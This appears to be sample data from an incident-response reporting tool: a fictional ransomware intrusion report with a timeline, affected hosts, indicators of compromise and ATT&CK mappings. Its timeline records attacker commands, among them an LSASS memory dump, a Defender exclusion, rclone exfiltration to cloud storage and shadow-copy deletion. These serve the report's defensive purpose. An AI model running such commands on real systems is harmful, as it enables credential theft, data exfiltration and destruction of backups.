# Operation Glasshouse (IR-2026-0142)

TLP:AMBER+STRICT · Lead analyst: J. Meyer · Generated 2026-07-15T10:00:00.000Z

## Summary

Commodity loader delivered by phishing to a finance workstation on 14 July 2026. The operator dumped LSASS within 25 minutes, recovered credentials for an over-privileged backup service account, and used pass-the-hash to reach a file server and then the domain controller. DCSync gave them the full domain. Roughly 39 GB of finance data was staged and exfiltrated to cloud storage before backups were destroyed and ransomware was staged for domain-wide deployment. Containment cut C2 at 17:58Z, before encryption ran.

This is example data shipped with the tool — replace it with your own case.

- 14 events across 5 hosts
- First observed activity: `2026-07-14 13:02:11 UTC` on **WKS-FIN-014** — Phishing email delivered with macro-enabled attachment
- Last observed activity: `2026-07-14 17:35:10 UTC` (span 4h 32m)
- Confirmed compromised: WKS-FIN-014, SRV-FILE-02, DC-CORP-01, SRV-BKP-01
- 14 distinct ATT&CK techniques, 11 unique indicators

## Key events

- `2026-07-14 13:02:11` **WKS-FIN-014** — Phishing email delivered with macro-enabled attachment (T1566.001)
- `2026-07-14 13:11:47` **WKS-FIN-014** — Macro executed, EXCEL.EXE spawned encoded PowerShell (T1059.001)
- `2026-07-14 13:12:09` **WKS-FIN-014** — First C2 beacon over HTTPS, 60s interval with jitter (T1071.001)
- `2026-07-14 13:26:30` **WKS-FIN-014** — LSASS memory dumped via signed binary proxy (T1003.001)
- `2026-07-14 14:02:44` **SRV-FILE-02** — Pass-the-hash authentication to admin share (T1550.002)
- `2026-07-14 15:10:03` **DC-CORP-01** — DCSync — directory replication of all domain secrets (T1003.006)
- `2026-07-14 15:44:21` **SRV-FILE-02** — Finance share archived into staging directory (T1560.001)
- `2026-07-14 16:20:37` **SRV-FILE-02** — Archive transferred to cloud storage over TLS (T1567.002)
- `2026-07-14 17:02:55` **SRV-BKP-01** — Shadow copies deleted and backup services stopped (T1490)
- `2026-07-14 17:35:10` **DC-CORP-01** — Ransomware staged for domain-wide deployment via new GPO (T1486)

## Affected systems

| Host | Address | Function | Status | Events | First seen | Last seen |
|---|---|---|---|---|---|---|
| WKS-FIN-014 | 10.20.4.31 | Finance workstation | Compromised | 6 | 2026-07-14 13:02:11 | 2026-07-14 13:40:15 |
| SRV-FILE-02 | 10.20.9.10 | Departmental file server | Compromised | 4 | 2026-07-14 14:02:44 | 2026-07-14 16:20:37 |
| DC-CORP-01 | 10.20.1.5 | Domain controller | Compromised | 3 | 2026-07-14 14:31:58 | 2026-07-14 17:35:10 |
| SRV-BKP-01 | 10.20.9.44 | Backup server | Compromised | 1 | 2026-07-14 17:02:55 | 2026-07-14 17:02:55 |
| VPN-GW-01 | 172.16.0.2 | Remote access gateway | Clean | 0 | — | — |

## Timeline

| Time | Host | Account | Technique | Activity | Confidence |
|---|---|---|---|---|---|
| 2026-07-14 13:02:11 | WKS-FIN-014 | CORP\j.reyes (standard user) | T1566.001 | Phishing email delivered with macro-enabled attachment | Confirmed |
| 2026-07-14 13:11:47 | WKS-FIN-014 | CORP\j.reyes (standard user) | T1059.001 | Macro executed, EXCEL.EXE spawned encoded PowerShell<br>`powershell.exe -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AC4A...` | Confirmed |
| 2026-07-14 13:12:09 | WKS-FIN-014 | CORP\j.reyes (standard user) | T1071.001 | First C2 beacon over HTTPS, 60s interval with jitter | Confirmed |
| 2026-07-14 13:14:52 | WKS-FIN-014 | CORP\j.reyes (standard user) | T1087.002 | Local and domain reconnaissance<br>`whoami /all net group "domain admins" /domain nltest /domain_trusts` | Confirmed |
| 2026-07-14 13:26:30 | WKS-FIN-014 | CORP\j.reyes (SYSTEM) | T1003.001 | LSASS memory dumped via signed binary proxy<br>`rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\ProgramData\lsass.dmp full` | Confirmed |
| 2026-07-14 13:40:15 | WKS-FIN-014 | CORP\j.reyes (local admin) | T1562.001 | Defender real-time protection exclusion added for C:\ProgramData<br>`powershell -c "Add-MpPreference -ExclusionPath C:\ProgramData"` | Confirmed |
| 2026-07-14 14:02:44 | SRV-FILE-02 ← WKS-FIN-014 | CORP\svc_backup (domain admin) | T1550.002 | Pass-the-hash authentication to admin share | Confirmed |
| 2026-07-14 14:05:12 | SRV-FILE-02 ← WKS-FIN-014 | CORP\svc_backup (domain admin) | T1570 | Tooling copied to target over SMB<br>`copy \\10.20.4.31\C$\ProgramData\rc.exe C:\Windows\Temp\rc.exe` | Confirmed |
| 2026-07-14 14:31:58 | DC-CORP-01 ← SRV-FILE-02 | CORP\svc_backup (domain admin) | T1558.003 | Kerberoasting — SPN ticket requests for 14 service accounts | High |
| 2026-07-14 15:10:03 | DC-CORP-01 ← SRV-FILE-02 | CORP\svc_backup (domain admin) | T1003.006 | DCSync — directory replication of all domain secrets | Confirmed |
| 2026-07-14 15:44:21 | SRV-FILE-02 | CORP\svc_backup (domain admin) | T1560.001 | Finance share archived into staging directory<br>`7z.exe a -mx1 -p C:\Windows\Temp\arch.7z \\SRV-FILE-02\finance\*` | Confirmed |
| 2026-07-14 16:20:37 | SRV-FILE-02 | CORP\svc_backup (domain admin) | T1567.002 | Archive transferred to cloud storage over TLS<br>`rc.exe copy C:\Windows\Temp\arch.7z remote:bk --transfers 8` | Confirmed |
| 2026-07-14 17:02:55 | SRV-BKP-01 ← SRV-FILE-02 | CORP\svc_backup (domain admin) | T1490 | Shadow copies deleted and backup services stopped<br>`vssadmin.exe delete shadows /all /quiet net stop "Veeam Backup Service" /y` | Confirmed |
| 2026-07-14 17:35:10 | DC-CORP-01 | CORP\svc_backup (domain admin) | T1486 | Ransomware staged for domain-wide deployment via new GPO | Confirmed |

## Indicators of compromise

| Type | Indicator | Sightings | Hosts |
|---|---|---|---|
| sha256 | `9f2b1c7a44d3e5f6081a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f70` | 1 | WKS-FIN-014 |
| filename | `Invoice_Q3_2026.xlsm` | 1 | WKS-FIN-014 |
| ip | `185.243.115.44` | 1 | WKS-FIN-014 |
| filepath | `C:\ProgramData\lsass.dmp` | 1 | WKS-FIN-014 |
| registry | `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths` | 1 | WKS-FIN-014 |
| useraccount | `CORP\svc_backup` | 1 | SRV-FILE-02 |
| filename | `rclone.exe` | 1 | SRV-FILE-02 |
| useraccount | `CORP\krbtgt` | 1 | DC-CORP-01 |
| filepath | `C:\Windows\Temp\arch.7z` | 1 | SRV-FILE-02 |
| domain | `mega.nz` | 1 | SRV-FILE-02 |
| filename | `svchost32.exe` | 1 | DC-CORP-01 |

## ATT&CK coverage

- **Initial Access** — T1566.001 Spearphishing Attachment
- **Execution** — T1059.001 PowerShell
- **Defense Evasion** — T1562.001 Disable or Modify Tools
- **Credential Access** — T1003.001 LSASS Memory; T1003.006 DCSync; T1558.003 Kerberoasting
- **Discovery** — T1087.002 Domain Account
- **Lateral Movement** — T1570 Lateral Tool Transfer; T1550.002 Pass the Hash
- **Collection** — T1560.001 Archive via Utility
- **Command and Control** — T1071.001 Web Protocols
- **Exfiltration** — T1567.002 Exfiltration to Cloud Storage
- **Impact** — T1486 Data Encrypted for Impact; T1490 Inhibit System Recovery
